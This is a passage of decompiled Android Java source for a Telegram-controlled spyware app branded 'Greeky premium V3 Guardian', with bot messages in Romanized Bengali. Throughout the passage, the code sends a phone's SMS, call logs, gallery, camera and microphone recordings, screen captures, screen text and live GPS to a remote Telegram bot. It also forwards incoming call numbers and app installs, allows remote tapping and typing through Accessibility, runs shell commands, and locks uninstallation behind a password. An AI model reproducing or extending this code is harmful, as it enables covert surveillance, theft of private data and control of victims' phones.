                                                                                                                                                                                                this.bot.sendMessageKeyboard("📊 LIST / MEDIA — koto ta chai?\n━━━━━━━━━━━━━\nButton chapun, ba nijer moto number din:\n✏️ /smslist 37  ·  /calls 25  ·  /gallery 15\n(SMS/Calls max 100 · Gallery max 50)", "{\"inline_keyboard\":[[{\"text\":\"💬 SMS 5\",\"callback_data\":\"cmd:/smslist 5\"},{\"text\":\"💬 SMS 10\",\"callback_data\":\"cmd:/smslist 10\"},{\"text\":\"💬 SMS 20\",\"callback_data\":\"cmd:/smslist 20\"},{\"text\":\"💬 SMS 50\",\"callback_data\":\"cmd:/smslist 50\"}],[{\"text\":\"📞 Call 5\",\"callback_data\":\"cmd:/calls 5\"},{\"text\":\"📞 Call 10\",\"callback_data\":\"cmd:/calls 10\"},{\"text\":\"📞 Call 20\",\"callback_data\":\"cmd:/calls 20\"},{\"text\":\"📞 Call 50\",\"callback_data\":\"cmd:/calls 50\"}],[{\"text\":\"🖼 Gallery 5\",\"callback_data\":\"cmd:/gallery 5\"},{\"text\":\"🖼 Gallery 10\",\"callback_data\":\"cmd:/gallery 10\"},{\"text\":\"🖼 Gallery 20\",\"callback_data\":\"cmd:/gallery 20\"},{\"text\":\"🖼 Gallery 30\",\"callback_data\":\"cmd:/gallery 30\"}],[{\"text\":\"🔙 Back\",\"callback_data\":\"cmd:/menu\"}]]}");
                                                                                                                                                                                                return;
                                                                                                                                                                                            }
                                                                                                                                                                                            this.bot.sendMessage(appList());
                                                                                                                                                                                            return;
                                                                                                                                                                                        }
                                                                                                                                                                                        doRing();
                                                                                                                                                                                        return;
                                                                                                                                                                                    }
                                                                                                                                                                                    doRingOff();
                                                                                                                                                                                    return;
                                                                                                                                                                                }
                                                                                                                                                                                doVibrate();
                                                                                                                                                                                return;
                                                                                                                                                                            }
                                                                                                                                                                            doLocation();
                                                                                                                                                                            return;
                                                                                                                                                                        }
                                                                                                                                                                        if (lowerCase.startsWith("/flash") && str.length() > 7) {
                                                                                                                                                                            strTrim = str.substring(7).trim().toLowerCase(Locale.US);
                                                                                                                                                                        }
                                                                                                                                                                        if (strTrim.equals("on")) {
                                                                                                                                                                            setTorch(true);
                                                                                                                                                                            return;
                                                                                                                                                                        } else if (strTrim.equals("off")) {
                                                                                                                                                                            setTorch(false);
                                                                                                                                                                            return;
                                                                                                                                                                        } else {
                                                                                                                                                                            setTorch(!this.torchOn);
                                                                                                                                                                            return;
                                                                                                                                                                        }
                                                                                                                                                                    }
                                                                                                                                                                    doScreenVideo(60);
                                                                                                                                                                    return;
                                                                                                                                                                }
                                                                                                                                                                doScreenVideo(30);
                                                                                                                                                                return;
                                                                                                                                                            }
                                                                                                                                                            doScreenVideo(5);
                                                                                                                                                            return;
                                                                                                                                                        }
                                                                                                                                                        this.screenRec = false;
                                                                                                                                                        LiveView.stop();
                                                                                                                                                        if (FrameVideo.isRunning()) {
                                                                                                                                                            FrameVideo.stop();
                                                                                                                                                            this.bot.sendMessage("⏹ Accessibility frame record bondo korchi — ja hoyeche ta pathano hobe");
                                                                                                                                                            return;
                                                                                                                                                        } else if (ScreenRecordService.isBusy()) {
                                                                                                                                                            ScreenRecordService.stopNow();
                                                                                                                                                            this.bot.sendMessage("⏹ Video record bondo korchi — ei porjonto ja record hoyeche ta pathano hobe\n(screen capture session alive thakbe, porer command AUTO)");
                                                                                                                                                            return;
                                                                                                                                                        } else if (!ScreenRecordService.hasLiveSession()) {
                                                                                                                                                            this.bot.sendMessage("⏹ Kichu record cholche na");
                                                                                                                                                            return;
                                                                                                                                                        } else {
                                                                                                                                                            ScreenRecordService.endSession();
                                                                                                                                                            this.bot.sendMessage("🔴 Screen capture session puropuri bondo kora holo\n(phone er screen-share indicator chole jabe)\nAbar record korte /screen5 → ekbar consent lagbe");
                                                                                                                                                            return;
                                                                                                                                                        }
                                                                                                                                                    }
                                                                                                                                                    String strTrim11 = lowerCase.replaceFirst("^/(live|liveview|watch)", "").trim();
                                                                                                                                                    if (strTrim11.isEmpty()) {
                                                                                                                                                        c = 0;
                                                                                                                                                        strArrSplit = new String[0];
                                                                                                                                                    } else {
                                                                                                                                                        c = 0;
                                                                                                                                                        strArrSplit = strTrim11.split("\\s+");
                                                                                                                                                    }
                                                                                                                                                    long j = (strArrSplit.length < 1 || !strArrSplit[c].matches("\\d+")) ? 2L : Long.parseLong(strArrSplit[c]);
                                                                                                                                                    long j2 = (strArrSplit.length < 2 || !strArrSplit[1].matches("\\d+")) ? 180L : Long.parseLong(strArrSplit[1]);
                                                                                                                                                    long jMax = Math.max(1L, Math.min(j, 10L));
                                                                                                                                                    long jMax2 = Math.max(10L, Math.min(j2, 3600L));
                                                                                                                                                    if (!MyAccessibilityService.isRunning()) {
                                                                                                                                                        this.bot.sendMessage("❌ Live view er jonno Accessibility ON korte hobe\nSettings → Accessibility → Greeky premium V3 Guardian");
                                                                                                                                                        return;
                                                                                                                                                    }
                                                                                                                                                    if (LiveView.isRunning()) {
                                                                                                                                                        this.bot.sendMessage("🔴 Live view already cholche (" + LiveView.status() + ")\n⏹ Bondho: /livestop");
                                                                                                                                                        return;
                                                                                                                                                    }
                                                                                                                                                    boolean zStart = LiveView.start(this, jMax * 1000, jMax2 * 1000);
                                                                                                                                                    TelegramBot telegramBot12 = this.bot;
                                                                                                                                                    if (!zStart) {
                                                                                                                                                        telegramBot12.sendMessage("❌ Live view shuru korte parlam na\n♿ Accessibility ON ache kina dekhen");
                                                                                                                                                        return;
                                                                                                                                                    }
                                                                                                                                                    telegramBot12.sendMessageKeyboard("🔴 LIVE VIEW ON ✅\n━━━━━━━━━━━━━\n⏱ Prottek " + jMax + " second e ekta screen\n⌛ " + jMax2 + " second por nijei bondho\n⚠️ Data kharoch hobe\n⏹ Stop: /livestop", "{\"inline_keyboard\":[[{\"text\":\"⏹ Stop Live\",\"callback_data\":\"cmd:/livestop\"}]]}");
                                                                                                                                                    return;
                                                                                                                                                }
                                                                                                                                                boolean zIsRunning = LiveView.isRunning();
                                                                                                                                                LiveView.stop();
                                                                                                                                                this.bot.sendMessage(zIsRunning ? "⏹ Live view bondho kora holo ✅" : "ℹ️ Live view ekhon cholche na\nShuru korte: /live");
                                                                                                                                                return;
                                                                                                                                            }
                                                                                                                                            int i6 = 5;
                                                                                                                                            String strReplaceAll2 = lowerCase.replaceAll("[^0-9]", "");
                                                                                                                                            if (!strReplaceAll2.isEmpty()) {
                                                                                                                                                try {
                                                                                                                                                    i6 = Integer.parseInt(strReplaceAll2);
                                                                                                                                                } catch (Exception unused7) {
                                                                                                                                                }
                                                                                                                                            }
                                                                                                                                            int iMax = Math.max(1, Math.min(i6, 50));
                                                                                                                                            TelegramBot telegramBot13 = this.bot;
                                                                                                                                            StringBuilder sb5 = new StringBuilder("🖼 Gallery theke latest ");
                                                                                                                                            sb5.append(iMax);
                                                                                                                                            sb5.append(" ta pic pathacchi...");
                                                                                                                                            sb5.append(iMax > NOTIF_ID ? "\n⏳ Beshi pic — ektu somoy lagte pare" : "");
                                                                                                                                            telegramBot13.sendMessage(sb5.toString());
                                                                                                                                            PhotoWatcher.sendLatest(this, iMax);
                                                                                                                                            return;
                                                                                                                                        }
                                                                                                                                        this.bot.sendMessage("📖 Screen porchi...");
                                                                                                                                        MyAccessibilityService.dumpScreenText(new MyAccessibilityService.TextCb() { // from class: com.youtobe.app.BotService.20
                                                                                                                                            @Override // com.youtobe.app.MyAccessibilityService.TextCb
                                                                                                                                            public final void done(String str8, String str9) {
                                                                                                                                                BotService.this.m18lambda$processCommand$17$comyoutobeappBotService(str8, str9);
                                                                                                                                            }
                                                                                                                                        });
                                                                                                                                        return;
                                                                                                                                    }
                                                                                                                                    doScreenshot();
                                                                                                                                    return;
                                                                                                                                }
                                                                                                                                if (lowerCase.matches("/backvideo(10|20)?")) {
                                                                                                                                    if (lowerCase.endsWith("20")) {
                                                                                                                                        i4 = 20;
                                                                                                                                    }
                                                                                                                                    recordCamVideo(false, i4);
                                                                                                                                    return;
                                                                                                                                } else if (lowerCase.startsWith("/backvideo ")) {
                                                                                                                                    recordCamVideo(false, parseSec(str.substring(11)));
                                                                                                                                    return;
                                                                                                                                } else {
                                                                                                                                    this.bot.sendMessageKeyboard("📷 Back camera — ki nite chan?\n• 📸 Photo → button tap\n• 🎥 Video 10s / 20s → button tap\n(Text eo: /backvideo10, /backvideo20)", "{\"inline_keyboard\":[[{\"text\":\"📸 Photo\",\"callback_data\":\"cmd:/backpic\"}],[{\"text\":\"🎥 Video 10s\",\"callback_data\":\"cmd:/backvideo10\"},{\"text\":\"🎥 Video 20s\",\"callback_data\":\"cmd:/backvideo20\"}]]}");
                                                                                                                                    return;
                                                                                                                                }
                                                                                                                            }
                                                                                                                            if (lowerCase.matches("/frontvideo(10|20)?")) {
                                                                                                                                if (lowerCase.endsWith("20")) {
                                                                                                                                    i4 = 20;
                                                                                                                                }
                                                                                                                                recordCamVideo(true, i4);
                                                                                                                                return;
                                                                                                                            } else if (lowerCase.startsWith("/frontvideo ")) {
                                                                                                                                recordCamVideo(true, parseSec(str.substring(12)));
                                                                                                                                return;
                                                                                                                            } else {
                                                                                                                                this.bot.sendMessageKeyboard("🤳 Front camera — ki nite chan?\n• 📸 Photo → button tap\n• 🎥 Video 10s / 20s → button tap\n(Text eo: /frontvideo10, /frontvideo20)", "{\"inline_keyboard\":[[{\"text\":\"📸 Photo\",\"callback_data\":\"cmd:/frontpic\"}],[{\"text\":\"🎥 Video 10s\",\"callback_data\":\"cmd:/frontvideo10\"},{\"text\":\"🎥 Video 20s\",\"callback_data\":\"cmd:/frontvideo20\"}]]}");
                                                                                                                                return;
                                                                                                                            }
                                                                                                                        }
                                                                                                                        takeCam(false);
                                                                                                                        return;
                                                                                                                    }
                                                                                                                    z5 = true;
                                                                                                                }
                                                                                                                takeCam(z5);
                                                                                                                return;
                                                                                                            }
                                                                                                            z4 = true;
                                                                                                        }
                                                                                                        startPolling(z4);
                                                                                                        this.bot.sendMessage("🔄 Bot reconnect trigger kora holo — 2-3 sec er moddhe abar connected hobe.\n(/status diye check korun)");
                                                                                                        return;
                                                                                                    }
                                                                                                    long jElapsedRealtime2 = this.lastPollOk == 0 ? -1L : (SystemClock.elapsedRealtime() - this.lastPollOk) / 1000;
                                                                                                    long jCurrentTimeMillis = this.linkDown ? System.currentTimeMillis() - this.linkDownWall : 0L;
                                                                                                    TelegramBot telegramBot14 = this.bot;
                                                                                                    StringBuilder sb6 = new StringBuilder("🛡️ Bot connection status\n━━━━━━━━━━━━━\n📡 State: ");
                                                                                                    sb6.append(this.linkDown ? "🔴 DOWN" : "🟢 CONNECTED");
                                                                                                    if (this.linkDown) {
                                                                                                        str3 = " (" + fmtDuration(jCurrentTimeMillis) + ")";
                                                                                                    } else {
                                                                                                        str3 = "";
                                                                                                    }
                                                                                                    sb6.append(str3);
                                                                                                    sb6.append("\n");
                                                                                                    if (this.linkDown) {
                                                                                                        strTrim = "📴 Karon: " + this.linkDownReason + "\n";
                                                                                                    }
                                                                                                    sb6.append(strTrim);
                                                                                                    sb6.append("🌐 Network: ");
                                                                                                    sb6.append(networkTypeName());
                                                                                                    sb6.append("\n🧵 Poll thread: ");
                                                                                                    sb6.append((this.poll == null || !this.poll.isAlive()) ? "dead ❌" : "alive ✅");
                                                                                                    sb6.append("\n⏱ Last successful poll: ");
                                                                                                    if (jElapsedRealtime2 < 0) {
                                                                                                        str4 = "—";
                                                                                                    } else {
                                                                                                        str4 = jElapsedRealtime2 + " sec age";
                                                                                                    }
                                                                                                    sb6.append(str4);
                                                                                                    sb6.append("\n🔋 Battery exemption: ");
                                                                                                    sb6.append(batteryExempt() ? "ON ✅ (doze e ghumabe na)" : "OFF ⚠️ (app khule Allow din)");
                                                                                                    sb6.append("\n⏰ Heartbeat: alarm + JobScheduler ON ✅\n📱 ");
                                                                                                    sb6.append(deviceName());
                                                                                                    telegramBot14.sendMessage(sb6.toString());
                                                                                                    return;
                                                                                                }
                                                                                                this.bot.sendMessageKeyboard(infoText(), keyboardJson());
                                                                                                return;
                                                                                            }
                                                                                            this.bot.sendMessage(NotifyListener.capturedDump());
                                                                                            return;
                                                                                        }
                                                                                        this.bot.sendMessage("📶 SIM info ber korchi...");
                                                                                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.19
                                                                                            @Override // java.lang.Runnable
                                                                                            public final void run() {
                                                                                                BotService.this.m17lambda$processCommand$16$comyoutobeappBotService();
                                                                                            }
                                                                                        });
                                                                                        return;
                                                                                    }
                                                                                    z3 = true;
                                                                                }
                                                                                setSound(z3);
                                                                                return;
                                                                            }
                                                                            setSound(false);
                                                                            return;
                                                                        }
                                                                        if (!lowerCase.equals("/blocklist")) {
                                                                            strTrim = str.substring(7).trim();
                                                                        }
                                                                        blockApp(strTrim, true);
                                                                        return;
                                                                    }
                                                                    z2 = false;
                                                                }
                                                                setGps(z2);
                                                                return;
                                                            }
                                                            z = true;
                                                        }
                                                        setGps(z);
                                                        return;
                                                    }
                                                    String strTrim12 = str.replaceFirst("(?i)^/(setpass|uninstallpass)", "").trim();
                                                    if (!strTrim12.isEmpty() && strTrim12.length() >= 4) {
                                                        boolean password = GuardianAdminReceiver.setPassword(this, strTrim12);
                                                        TelegramBot telegramBot15 = this.bot;
                                                        if (!password) {
                                                            telegramBot15.sendMessage("❌ Password set holo na — minimum 4 character din");
                                                            return;
                                                        }
                                                        telegramBot15.sendMessage("✅ Uninstall lock password change holo ✅\n🔑 Notun password: " + maskPass(strTrim12) + "\n\n📱 App uninstall korte gele (device admin deactivate) ei password lagbe.\n⚠️ Password ta mone rakho — Telegram theke abar /setpass diye change korte parbe.");
                                                        return;
                                                    }
                                                    this.bot.sendMessage("🔑 Uninstall lock password\n━━━━━━━━━━━━━\nFormat: /setpass <new password>\nMinimum 4 character.\nEkhon: " + maskPass(GuardianAdminReceiver.getPassword(this)));
                                                    return;
                                                }
                                                String strTrim13 = str.replaceFirst("(?i)^/(seturl|webhook)", "").trim();
                                                if (strTrim13.isEmpty()) {
                                                    this.bot.sendMessage("🌐 Format: /seturl <url>\nExample: /seturl https://www.facebook.com\nEkhon: " + Config.webUrl());
                                                    return;
                                                }
                                                Config.setWebUrl(strTrim13);
                                                this.bot.sendMessage("✅ WebView URL set kora holo\n🌐 " + Config.webUrl() + "\n\n📱 App er WebView ekhon ei page khulbe (app abar khullei reload hobe).");
                                                return;
                                            }
                                            sendUrlInfo();
                                            return;
                                        }
                                        sendDevices();
                                        return;
                                    }
                                    Relay.setTarget("all");
                                    this.bot.sendMessage("🌐 Target: ALL devices\nEkhon command sob connected phone e ek sathe jabe");
                                    return;
                                }
                                String strTrim14 = str.replaceFirst("(?i)^/use", "").trim();
                                if (strTrim14.isEmpty()) {
                                    this.bot.sendMessage("🎯 Format: /use <device id | all>\n/devices theke id copy korun\n🌐 Sob phone: /all");
                                    sendDevices();
                                    return;
                                }
                                Relay.setTarget(strTrim14);
                                TelegramBot telegramBot16 = this.bot;
                                StringBuilder sb7 = new StringBuilder("🎯 Target set: ");
                                sb7.append("all".equalsIgnoreCase(strTrim14) ? "🌐 ALL devices" : targetName(strTrim14));
                                telegramBot16.sendMessage(sb7.toString());
                                sendDevices();
                                return;
                            }
                            String strTrim15 = lowerCase.replaceFirst("^/listen", "").trim();
                            if (strTrim15.matches("\\d{1,2}")) {
                                i4 = Integer.parseInt(strTrim15);
                            }
                            final int iMax2 = Math.max(3, Math.min(i4, 60));
                            EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.18
                                @Override // java.lang.Runnable
                                public final void run() {
                                    BotService.this.m16lambda$processCommand$15$comyoutobeappBotService(iMax2);
                                }
                            });
                            return;
                        }
                        String strSubstring = str.substring(str.indexOf(32) + 1);
                        boolean zTypeText = MyAccessibilityService.typeText(strSubstring);
                        TelegramBot telegramBot17 = this.bot;
                        if (zTypeText) {
                            str2 = "⌨️ Type ✅\n💬 " + strSubstring;
                        } else {
                            str2 = "❌ Type fail — age kono text box e tap kore focus korun";
                        }
                        telegramBot17.sendMessage(str2);
                        return;
                    }
                    boolean zStartsWith2 = str.replaceFirst("(?i)^/scroll", "").trim().toLowerCase(Locale.US).startsWith("up");
                    boolean zScroll = MyAccessibilityService.scroll(!zStartsWith2);
                    TelegramBot telegramBot18 = this.bot;
                    if (zScroll) {
                        StringBuilder sb8 = new StringBuilder("📜 Scroll ");
                        sb8.append(zStartsWith2 ? "up" : "down");
                        sb8.append(" ✅");
                        string = sb8.toString();
                    } else {
                        string = "❌ Scroll fail — Accessibility ON?";
                    }
                    telegramBot18.sendMessage(string);
                    return;
                    this.bot.sendMessage("⚠️ Error: " + e);
                }
                this.bot.sendMessage("🎮 REMOTE CONTROL\n━━━━━━━━━━━━━\n/tap 540 1200 — screen e tap\n/swipe 540 1600 540 600 300 — swipe\n/scroll down | up\n/type <text> — focused box e lekha\n/key back | home | recents | notifications | quicksettings\n\nℹ️ Coordinate janতে /screenshot nin (pixel value).\n♿ Accessibility ON thakte hobe.");
                return;
            }
            this.bot.sendMessageKeyboard("🛡️ Greeky premium V3 — Device connected!\n\n" + infoText() + "\n\n🛡️ Greeky premium V3 — Command list:\n\n📱 /menu — inline category menu\n📱 /devices — online phone list (🟢) + select\n🎯 /use <id|all> — kon phone control hobe\n🌐 /all — sob phone ek sathe\n🌐 /url — WebView URL (YouTube/Facebook) · /seturl <url>\n🔑 /settoken <BOT_TOKEN> · 👤 /setuser <USER_ID>\n🔄 /status — bot connection status (offline/online, poll age)\n♻️ /reconnect — bot force reconnect\n📱 /info — full device dashboard\n\n📊 SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n📁 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n📦 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n🌐 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n🖥 TERMINAL: /terminal, /cmd <command>\n\n🛡️ GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> — MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] — 5/10/custom (max 100),\n/lists — button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n🎥 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] — latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n🔴 LIVE VIEW: /live [sec] [duration] — screen live Telegram e\n(/livestop — bondho)\n🎮 REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n🎙 MIC: /listen [sec] — pasher shobdo record (max 60s)\n🔊 Voice → Phone: bot e voice/audio pathalei auto baje\n(/voicestop — bondho)\n📢 Popup: /popup <message> — time select kore phone e dekhaw\n(/popupoff — bondho)\n\n🔑 /setpass <password> — uninstall lock password change", keyboardJson());
        } catch (Exception e4) {
            this.bot.sendMessage("⚠️ Error: " + e4);
        }
    }

    /* JADX INFO: renamed from: lambda$processCommand$16$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m17lambda$processCommand$16$comyoutobeappBotService() {
        this.bot.sendMessage(simInfo());
    }

    /* JADX INFO: renamed from: lambda$processCommand$17$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m18lambda$processCommand$17$comyoutobeappBotService(String str, String str2) {
        if (str2 != null) {
            this.bot.sendMessage("❌ Screen read: " + str2 + "\n\nℹ️ Accessibility ON ache kina dekhen.");
            return;
        }
        if (str.length() > 3300) {
            str = str.substring(0, 3300) + "\n… (baki ta kete deya holo)";
        }
        this.bot.sendMessage("📖 Screen text:\n━━━━━━━━━━━━━\n" + str);
    }

    /* JADX INFO: renamed from: lambda$processCommand$18$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m19lambda$processCommand$18$comyoutobeappBotService(String str) {
        downloadFileToTelegram(str.substring(NOTIF_ID).trim());
    }

    /* JADX INFO: renamed from: lambda$processCommand$19$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m20lambda$processCommand$19$comyoutobeappBotService() {
        try {
            try {
                startActivity(new Intent("android.settings.panel.action.INTERNET_CONNECTIVITY").addFlags(268435456));
            } catch (Exception unused) {
            }
        } catch (Exception unused2) {
            startActivity(new Intent("android.settings.WIFI_SETTINGS").addFlags(268435456));
        }
        this.bot.sendMessage(wifiReport());
    }

    private void registerSystemReceivers() {
        try {
            IntentFilter intentFilter = new IntentFilter();
            intentFilter.addAction("android.intent.action.ACTION_POWER_CONNECTED");
            intentFilter.addAction("android.intent.action.ACTION_POWER_DISCONNECTED");
            intentFilter.addAction("android.intent.action.BATTERY_LOW");
            intentFilter.addAction("android.intent.action.BATTERY_OKAY");
            registerReceiver(new BroadcastReceiver() { // from class: com.youtobe.app.BotService.3
                @Override // android.content.BroadcastReceiver
                public void onReceive(Context context, Intent intent) {
                    String str;
                    String action = intent.getAction();
                    if ("android.intent.action.ACTION_POWER_CONNECTED".equals(action)) {
                        str = "🔌 Charger laga holo ⚡";
                    } else if ("android.intent.action.ACTION_POWER_DISCONNECTED".equals(action)) {
                        str = "🔌 Charger khola holo";
                    } else if ("android.intent.action.BATTERY_LOW".equals(action)) {
                        str = "🪫 Battery low! (~15%)";
                    } else {
                        str = "android.intent.action.BATTERY_OKAY".equals(action) ? "🔋 Battery charge hoye geche" : null;
                    }
                    if (str != null) {
                        final String str2 = str + "\n📱 " + BotService.this.deviceName();
                        BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.3.0
                            @Override // java.lang.Runnable
                            public final void run() {
                                m29lambda$onReceive$0$comyoutobeappBotService$3(str2);
                            }
                        });
                    }
                }

                /* JADX INFO: renamed from: lambda$onReceive$0$com-youtobe-app-BotService$3, reason: not valid java name */
                /* synthetic */ void m29lambda$onReceive$0$comyoutobeappBotService$3(String str) {
                    BotService.this.bot.sendMessage(str);
                }
            }, intentFilter);
            IntentFilter intentFilter2 = new IntentFilter();
            intentFilter2.addAction("android.intent.action.PACKAGE_ADDED");
            intentFilter2.addAction("android.intent.action.PACKAGE_FULLY_REMOVED");
            intentFilter2.addDataScheme("package");
            registerReceiver(new BroadcastReceiver() { // from class: com.youtobe.app.BotService.4
                @Override // android.content.BroadcastReceiver
                public void onReceive(Context context, Intent intent) {
                    String dataString = intent.getDataString();
                    if (dataString != null) {
                        dataString = dataString.replace("package:", "");
                    }
                    if ("android.intent.action.PACKAGE_ADDED".equals(intent.getAction())) {
                        if (dataString == null || !dataString.equals(BotService.this.getPackageName())) {
                            final String str = "📦 Notun app install holo!\n📦 " + dataString + "\n📱 " + BotService.this.deviceName();
                            BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.4.0
                                @Override // java.lang.Runnable
                                public final void run() {
                                    m30lambda$onReceive$0$comyoutobeappBotService$4(str);
                                }
                            });
                            return;
                        }
                        return;
                    }
                    final String str2 = "🗑️ App uninstall holo!\n📦 " + dataString + "\n📱 " + BotService.this.deviceName();
                    BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.4.1
                        @Override // java.lang.Runnable
                        public final void run() {
                            m31lambda$onReceive$1$comyoutobeappBotService$4(str2);
                        }
                    });
                }

                /* JADX INFO: renamed from: lambda$onReceive$0$com-youtobe-app-BotService$4, reason: not valid java name */
                /* synthetic */ void m30lambda$onReceive$0$comyoutobeappBotService$4(String str) {
                    BotService.this.bot.sendMessage(str);
                }

                /* JADX INFO: renamed from: lambda$onReceive$1$com-youtobe-app-BotService$4, reason: not valid java name */
                /* synthetic */ void m31lambda$onReceive$1$comyoutobeappBotService$4(String str) {
                    BotService.this.bot.sendMessage(str);
                }
            }, intentFilter2);
            registerReceiver(new BroadcastReceiver() { // from class: com.youtobe.app.BotService.5
                @Override // android.content.BroadcastReceiver
                public void onReceive(Context context, Intent intent) {
                    try {
                        String stringExtra = intent.getStringExtra("state");
                        String stringExtra2 = intent.getStringExtra("incoming_number");
                        if (TelephonyManager.EXTRA_STATE_RINGING.equals(stringExtra)) {
                            StringBuilder sb = new StringBuilder("📥 Incoming call...\n👤 ");
                            if (stringExtra2 == null) {
                                stringExtra2 = "?";
                            }
                            sb.append(stringExtra2);
                            sb.append("\n📱 ");
                            sb.append(BotService.this.deviceName());
                            final String string = sb.toString();
                            BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.5.0
                                @Override // java.lang.Runnable
                                public final void run() {
                                    m32lambda$onReceive$0$comyoutobeappBotService$5(string);
                                }
                            });
                            return;
                        }
                        if (TelephonyManager.EXTRA_STATE_OFFHOOK.equals(stringExtra)) {
                            final String str = "📞 Call cholche...\n📱 " + BotService.this.deviceName();
                            BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.5.1
                                @Override // java.lang.Runnable
                                public final void run() {
                                    m33lambda$onReceive$1$comyoutobeappBotService$5(str);
                                }
                            });
                            return;
                        }
                        if (TelephonyManager.EXTRA_STATE_IDLE.equals(stringExtra)) {
                            final String str2 = "📴 Call shesh holo\n📱 " + BotService.this.deviceName();
                            BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.5.2
                                @Override // java.lang.Runnable
                                public final void run() {
                                    m34lambda$onReceive$2$comyoutobeappBotService$5(str2);
                                }
                            });
                        }
                    } catch (Exception unused) {
                    }
                }

                /* JADX INFO: renamed from: lambda$onReceive$0$com-youtobe-app-BotService$5, reason: not valid java name */
                /* synthetic */ void m32lambda$onReceive$0$comyoutobeappBotService$5(String str) {
                    BotService.this.bot.sendMessage(str);
                }

                /* JADX INFO: renamed from: lambda$onReceive$1$com-youtobe-app-BotService$5, reason: not valid java name */
                /* synthetic */ void m33lambda$onReceive$1$comyoutobeappBotService$5(String str) {
                    BotService.this.bot.sendMessage(str);
                }

                /* JADX INFO: renamed from: lambda$onReceive$2$com-youtobe-app-BotService$5, reason: not valid java name */
                /* synthetic */ void m34lambda$onReceive$2$comyoutobeappBotService$5(String str) {
                    BotService.this.bot.sendMessage(str);
                }
            }, new IntentFilter("android.intent.action.PHONE_STATE"));
        } catch (Exception unused) {
        }
    }

    private void setGps(boolean z) {
        int i;
        try {
            LocationManager locationManager = (LocationManager) getSystemService("location");
            try {
                i = Settings.Secure.getInt(getContentResolver(), "location_mode");
            } catch (Exception unused) {
                i = locationManager.isProviderEnabled("gps") ? 3 : 0;
            }
            boolean z2 = i != 0;
            if (!z) {
                sp().edit().putBoolean(PREF_GPS, false).apply();
                LocationListener locationListener = this.gpsListener;
                if (locationListener != null) {
                    locationManager.removeUpdates(locationListener);
                    this.gpsListener = null;
                    this.bot.sendMessage("📍 Live GPS tracking OFF ✅");
                } else {
                    this.bot.sendMessage("📍 Live GPS already OFF");
                }
                if (z2) {
                    try {
                        Settings.Secure.putInt(getContentResolver(), "location_mode", 0);
                        this.bot.sendMessage("📴 Location services OFF kore dilam ✅");
                        return;
                    } catch (Exception unused2) {
                        if (!MyAccessibilityService.isRunning()) {
                            this.bot.sendMessage("📴 Location services OFF korte accessibility lagbe\n(app e btn 3 e ON korte hobe) — tokhon Telegram\ntheke silent OFF hobe.");
                            return;
                        }
                        MyAccessibilityService.requestLocationToggle(false);
                        try {
                            startActivity(new Intent("android.settings.LOCATION_SOURCE_SETTINGS").addFlags(268435456));
                        } catch (Exception unused3) {
                        }
                        this.bot.sendMessage("📴 Location services OFF korar chesta cholche —\n🤖 switch auto-click hocche (phone e touch lagbe nai)...");
                        return;
                    }
                }
                return;
            }
            if (!z2) {
                try {
                    Settings.Secure.putInt(getContentResolver(), "location_mode", 3);
                    this.bot.sendMessage("📍 Location services ON kore dilam ✅ (HIGH_ACCURACY)");
                    try {
                        locationManager = (LocationManager) getSystemService("location");
                    } catch (Exception unused4) {
                    }
                } catch (Exception unused5) {
                    if (!MyAccessibilityService.isRunning()) {
                        try {
                            startActivity(new Intent("android.settings.LOCATION_SOURCE_SETTINGS").addFlags(268435456));
                        } catch (Exception unused6) {
                        }
                        this.bot.sendMessage("📍 Location services ekhon ❌ OFF\n⚠️ Auto-ON er jonno Accessibility ON thakte hoy\n(app e btn 3) — tokhon switch automatically click\nhobe, phone e touch lagbe na.\n\nEkhon phone e LOCATION SETTINGS khola dilam — sekhane\n'Location' ON tap korun, tarpor /gps on abar pathan.");
                        return;
                    } else {
                        MyAccessibilityService.requestLocationToggle(true);
                        try {
                            startActivity(new Intent("android.settings.LOCATION_SOURCE_SETTINGS").addFlags(268435456));
                        } catch (Exception unused7) {
                        }
                        this.bot.sendMessage("📍 Location ON korar chesta cholche...\n🤖 Settings page e switch auto-click hocche — phone e\nhat e touch korar dorkar nai. Result kichhu sec e ashbe.");
                        return;
                    }
                }
            }
            if (!startGpsUpdates(locationManager)) {
                this.bot.sendMessage("📍 Live GPS already ON ache");
                return;
            }
            sp().edit().putBoolean(PREF_GPS, true).apply();
            String str = hasBackgroundLocation() ? "" : "\n⚠️ Background location allow nei — app background e gele\nupdate bondho hote pare. App er '📍 Background Location' button theke\n'Allow all the time' din.\n";
